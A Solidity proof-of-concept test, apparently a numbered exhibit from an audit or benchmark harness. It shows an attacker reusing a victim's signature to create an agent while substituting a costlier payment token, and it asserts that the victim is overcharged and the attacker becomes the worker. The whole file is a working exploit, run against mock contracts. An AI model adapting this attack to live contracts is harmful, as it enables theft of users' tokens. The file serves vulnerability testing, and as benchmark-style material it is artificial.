// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_225_L07_r1 is ExhibitHarness {
    MockERC20 internal expensiveToken;
    address internal victim;
    address internal attacker;
    uint256 internal constant VICTIM_PK = 0xA11CE;

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        attacker = address(0xB0B);
        expensiveToken = new MockERC20();

        _setupPayments();
        _fundVictim();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(expensiveToken));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        string memory proposal = "base64Proposal";
        string memory serverURL = "app.crestal.network";
        (bytes memory sig,) = generateSignature(projectId, proposal, serverURL);

        uint256 victimBefore = expensiveToken.balanceOf(victim);

        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            projectId, proposal, attacker, serverURL, address(expensiveToken), sig
        );

        uint256 victimAfter = expensiveToken.balanceOf(victim);
        assertEq(victimBefore - victimAfter, 500e18, "victim was not overcharged");

        (BlueprintCore.Status st, address workerAddr) = blueprint.requestDeploymentStatus(requestID);
        assertEq(workerAddr, attacker, "attacker is not the deployment worker");
        assertEq(uint256(st), uint256(BlueprintCore.Status.Pickup), "request not picked up");
    }

    function _setupPayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.addPaymentAddress(address(expensiveToken));
        blueprint.setCreateAgentTokenCost(address(expensiveToken), 500e18);
    }

    function _fundVictim() private {
        mockToken.mint(victim, 1000e18);
        expensiveToken.mint(victim, 1000e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        expensiveToken.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();
    }
}
